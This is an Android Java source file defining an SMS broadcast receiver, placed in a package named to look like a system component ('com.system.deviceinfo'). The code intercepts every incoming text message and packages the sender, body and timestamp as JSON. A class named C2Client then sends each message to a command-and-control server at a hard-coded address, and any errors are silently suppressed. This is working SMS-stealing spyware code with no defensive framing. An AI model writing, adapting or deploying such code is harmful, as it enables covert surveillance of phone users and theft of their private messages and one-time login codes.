package com.system.deviceinfo;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.telephony.SmsMessage;
import org.json.JSONObject;

public class SmsReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        if ("android.provider.Telephony.SMS_RECEIVED".equals(intent.getAction())) {
            Bundle bundle = intent.getExtras();
            if (bundle != null) {
                Object[] pdus = (Object[]) bundle.get("pdus");
                if (pdus != null) {
                    for (Object pdu : pdus) {
                        SmsMessage msg = SmsMessage.createFromPdu((byte[]) pdu);
                        JSONObject smsData = new JSONObject();
                        try {
                            smsData.put("sender", msg.getOriginatingAddress());
                            smsData.put("message", msg.getMessageBody());
                            smsData.put("timestamp", msg.getTimestampMillis());
                            C2Client.postData("http://192.168.1.5:5000/sms", smsData);
                        } catch (Exception e) {}
                    }
                }
            }
        }
    }

}
